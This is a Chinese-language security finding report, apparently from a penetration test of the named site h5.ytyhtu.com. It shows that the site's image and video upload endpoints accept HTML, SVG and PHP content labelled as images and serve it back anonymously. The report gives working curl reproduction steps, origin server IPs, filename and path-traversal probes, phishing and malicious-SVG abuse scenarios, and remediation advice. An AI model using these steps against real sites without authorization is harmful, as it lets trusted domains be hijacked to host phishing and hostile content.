# h5.ytyhtu.com 上传接口：Content-Type 决定落盘类型 + 零内容校验 → 任意主动内容匿名托管

## 一、漏洞本质

`POST /api/upload/image`（以及 `POST /api/upload/video`）在鉴权后，**只读取 multipart part 里客户端自己声明的 `Content-Type`，用固定映射表推出落盘扩展名**，对文件正文不做任何校验：不验魔数、不验图片能否解码、不做重编码、不比对声明 MIME 与实际内容。

服务端同时把文件名完全重写：

```
落盘名 = sha256(文件内容)[:32] + 由 Content-Type 映射出的扩展名
落盘路径 = /uploads/images/<YYYY-MM>/   （video 走 /uploads/videos/<YYYY-MM>/）
```

`filename` 字段、`../` 路径、双扩展名、`%00` 全部无效。回吐的 `{"url":"/uploads/images/2026-11/<32hex>.gif"}` 由 nginx 以纯静态方式匿名直出，`Content-Type` 跟扩展名走，且**没有 `X-Content-Type-Options: nosniff`、没有 `Content-Disposition`**（inline 渲染）；全站首页也无 CSP / X-Frame-Options。

结果：任何注册用户都可以把任意 HTML / SVG / JS / PHP 源码原样托管在受信域 `h5.ytyhtu.com` 的 `/uploads/` 下，并被任何人匿名取回。

**但不是代码执行**：扩展名被白名单强制改写为安全后缀，且 nginx 没有任何 PHP/FastCGI handler（该站是 Go 单体 + nginx 纯静态）。所以这是「受信域任意主动内容托管 + 存储型 XSS 的素材面」，不是 RCE / webshell。

## 二、前置条件

1. 一个有效 C 端账号与 JWT（自注册即可；本环境注册需在允许地区出口 + 有效邀请码）。本轮实测账号 `user_id=5620`，手机号/口令：`<REDACTED>` / `<REDACTED>`。
2. `curl --noproxy '*'` 直连。平台 mitm 代理会改写 multipart，是本接口最常见的假阴性来源。
3. 可选：目标经 Cloudflare 前置，需要双通道复核时用 `--resolve h5.ytyhtu.com:443:<源站IP>` 直连源站（本环境源站 `154.82.68.73`）。

## 三、复现步骤

```bash
H='https://h5.ytyhtu.com'
TOK='<C端JWT>'
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1'
```

### 步骤 0｜鉴权前置三态标定（建立基线，避免误判）

```bash
# a) 无 token + 空体 → 401|21B  {"error":"非预期"}
# b) 无 token + 合法 multipart → 401|21B {"error":"非预期"}
# c) 假 token → 401|24B {"error":"无效令牌"}
# d) 真 token + 畸形 multipart → 400|30B {"error":"未读取到文件"}
```

三态说明：接口确实挂了鉴权，不属于未授权上传；下面的缺陷是「鉴权后的内容校验缺失」。

### 步骤 1｜HTML 正文 + `type=image/gif`

```bash
printf '<html><body>HTMLMARK136203</body></html>' > t.html
curl -sS --noproxy '*' -X POST -H "Authorization: Bearer $TOK" -H "User-Agent: $UA" \
  -F 'file=@t.html;type=image/gif;filename=x.gif' \
  "$H/api/upload/image"
# → HTTP 200 | {"url":"/uploads/images/2026-11/fd1cd783df91fd4e7848be8c522f9529.gif"}
```

### 步骤 2｜匿名回读（决定性判据）

```bash
curl -sS --noproxy '*' -D - \
  "https://h5.ytyhtu.com/uploads/images/2026-11/fd1cd783df91fd4e7848be8c522f9529.gif"
```

实测响应：

```
HTTP/2 200
content-type: image/gif
content-length: 40
cache-control: public, max-age=604800
（无 X-Content-Type-Options、无 Content-Disposition）

<body>=<html><body>HTMLMARK136203</body></html>
```

正文逐字节原样，不经任何转码/占位。

### 步骤 3｜SVG 与 PHP 源码同样原样落盘

```bash
# SVG 正文 + type=image/png
printf '<svg xmlns="http://www.w3.org/2000/svg"><text>SVGMARK136203</text></svg>' > s.svg
# → /uploads/images/2026-11/87b705a944e5e2e8370d32adc986ef89.png
#   匿名 GET → 200|72B image/png，body 原样

# PHP 源码 + type=image/png
printf '<?php echo "PHPMARK136203"; ?>' > p.php
# → /uploads/images/2026-11/5f781d04de6392e2ae93005ac56f84fe.png
#   匿名 GET → 200|30B image/png，body 原样（未执行）
```

### 步骤 4｜后缀 / 路径逃逸证否

```bash
curl -sS --noproxy '*' -X POST -H "Authorization: Bearer $TOK" \
  -F 'file=@px.png;type=image/png;filename=a.php' "$H/api/upload/image"
# → 200 {"url":"/uploads/images/2026-11/ebf4f635a17d10d6eb46ba680b701424.png"}
```

`filename=a.PHP` / `a.PhP` / `a.png.php` / `a.php.png` / `a.png;.php` / `"a.png .php"` / `../../evil.png` / 300 字符长名 / 含 `%00` —— **全部返回同一个 URL**，filename 被完全丢弃。

命名规律已被实测锁定：

- 换内容后 URL 前缀变为 `10710b6844afaa6cd6c7f5894aa79219`，实测等于 `sha256(新内容)` 的前 32 位 hex；
- 扩展名只由 part 的 `Content-Type` 决定。

### 步骤 5｜MIME 白名单测绘（逐值实测）

- **放行**：`image/png`→`.png`、`image/gif`→`.gif`、`image/jpeg`→`.jpg`、`image/webp`→`.webp`；大小写变体（`IMAGE/PNG`）、带参数（`image/png;x=.php`、`image/png;base64`）同样放行。
- **拒绝 400|36B「不支持的文件类型」**：`image/svg+xml`、`image/svg`、`image/html`、`image/php`、`image/phtml`、`image/x-php`、`image/jsp`、`image/bmp`、`image/x-icon`、`image/tiff`、`image/avif`、`image/heic`、`image/apng`、`image/jpeg2000`、`image/jpg`、`image/pjpeg`、`image/x-png`、`text/*`、`application/*`。
- `/api/upload/video`：仅 `video/mp4`、`video/webm` 放行，其余 `video/*` 与 `octet-stream` 一律 400|36。

**关键**：`image/svg+xml` 被白名单挡在门外，所以 SVG **文件**无法以 svg 后缀落盘；但把 SVG 正文塞进 `image/png`/`image/gif` 的 part 就能落成 `.png`/`.gif`（正文仍是 SVG 源码），取回时按扩展名回 `image/png`。

### 步骤 6｜内容零校验的交叉证据

- GIF 魔数 + `image/png`、PNG 魔数 + `image/gif|jpeg|webp`：全部 200，魔数与声明 MIME 不匹配不报错。
- 零字节文件：200，落 `e3b0c44298fc1c149afbf4c8996fb924.png`（= `sha256("")[:32]`），取回 200|0B。
- 体积上限 10MB：10MB → 400|55B「文件过大，最大允许 10485760 字节」；25MB → 400|30B；50MB → nginx 413|594B。
- **无速率限制**：同一 token 连发 8 次上传全部 200，无 429。
- 无 base64 / 远端 URL 拉取通道：JSON base64、`{"url":...}`、urlencoded 提交均 400|30B「未读取到文件」。

### 步骤 7｜镜像部署与后台变体

- 第二部署 `154.91.82.188:8091`（`Host: h5.ytyhtu.com`）同一文件匿名 200|67B image/png，并额外带 `Access-Control-Allow-Origin: *`。
- 后台变体 `POST /api/admin/upload/image`（第二部署）：无 token → 401|21B「未授權」；假 token → 401|24B「無效令牌」；**有效 C 端 JWT → 401|30B「無管理員權限」**（验签通过但卡管理员角色闸，属正常的权限边界，不能拿 C 端 token 打后台）。

### 步骤 8｜入口存在性枚举（省一轮弯路）

以下路径 GET/POST 全 404|18B（不存在）：`/api/upload/{file,avatar,img,photo,picture,cover,upload,audio,import,attach,base64,media/upload,file/image}`、`/api/user/avatar`、`/api/user/upload`、`/api/profile/avatar`。
本目标真实存在的上传入口只有 `POST /api/upload/image`、`POST /api/upload/video`（及后台的 `/api/admin/upload/image`）。

## 四、代码执行轴证伪（不要夸大）

| 观测 | 结果 |
|---|---|
| `GET /uploads/images/2026-11/<name>.php` | 404|162B（nginx 原生 404） |
| 同目录 `<name>.html` / `.svg` / `.txt` | 404|162B |
| `/index.php` / `/test.php` / `/info.php` | 回落 SPA 200|16147B（无 PHP handler） |
| `/uploads/`、`/uploads/images/`、`/uploads/images/2026-11/` | 404|162B（无目录列举） |
| `/uploads/../`、`/uploads/%2e%2e/` | SPA 200|16147B |
| `/uploads/..%2f..%2fetc%2fpasswd` | 400|155B |

结论：无可执行 handler、无目录列举、无路径穿越读文件。上传面只能产「静态托管」，不能产 webshell。

## 五、判据汇总

三条同时满足才算命中：

| # | 观测 | 含义 |
|---|---|---|
| a | 上传 200 并回吐 `/uploads/...` 直链，扩展名 = part type 映射结果，与 `filename` 无关 | 落盘类型由客户端 CT 决定 |
| b | 不带任何凭据 GET 该直链 → 200，正文与提交内容逐字节一致 | 匿名可取且内容零校验 |
| c | 回读 `Content-Type` 跟随扩展名，且无 `X-Content-Type-Options` / `Content-Disposition` | 无 nosniff 兜底、inline 渲染 |

加分证据（用于锁死「零校验」）：GIF 魔数配 `image/png` 仍 200；零字节文件仍 200；PHP 源码原样回吐。

## 六、影响与定级依据（medium）

- 任意注册用户可把任意 HTML/SVG/JS 文本原样托管在受信域 `/uploads/` 下并匿名取回。
- 可用于：钓鱼落地页（以目标域名义分发）、恶意 SVG（被 `<img>`/`<object>` 引用时 SVG 内脚本/外链可执行）、绕过业务侧「仅图片」校验（下游若用扩展名/CT 判型则被骗过）、以目标域分发任意文件。
- **不构成直接存储型 XSS / 代码执行**：扩展名被强制为图片/视频后缀，现代浏览器按 `image/*` 渲染不会执行 HTML；因此定 medium 而非 high。

## 七、证伪条件

若出现下列任一，本条不成立：

1. 存在任一 `Content-Type` 能落出 `.php`/`.svg`/`.html`/`.js`，且取回时被 nginx 按该扩展名解析；
2. `/uploads` 下存在可执行 handler；
3. 服务端对内容做魔数/解码校验（HTML 正文会被拒）。

实测 6 类 MIME 白名单 + 8 类后缀变体 + 4 条 `.php` 路径全落 400|36 / 404|162，而 HTML/SVG/PHP 正文却被 200 接收并原样回吐 —— 反证成立。

## 八、修复建议

1. 落盘前做**内容判型**（magic number / 真实解码），与声明的 Content-Type 不一致即拒；图片一律重编码（丢弃全部附加数据）。
2. 回读侧补 `X-Content-Type-Options: nosniff` + `Content-Disposition: attachment`，并把上传目录放到**独立域名**（非业务主域），切断同源关系。
3. 全站补 CSP；对 `image/svg+xml` 类可执行格式要么拒收要么强制下载。
4. 上传加频率限制与配额，避免被当成免费图床/文件分发面。

## 九、原始证据落点

执行机：Windows/Host 侧 Git Bash + curl 8.18.0；时间 2026-11-13 08:10–08:40 UTC；经 Cloudflare 边缘与 `--resolve` 直连源站 `154.82.68.73` 双通道复核；样本与原始报文落于任务目录 `evidence/` 与 `up/`。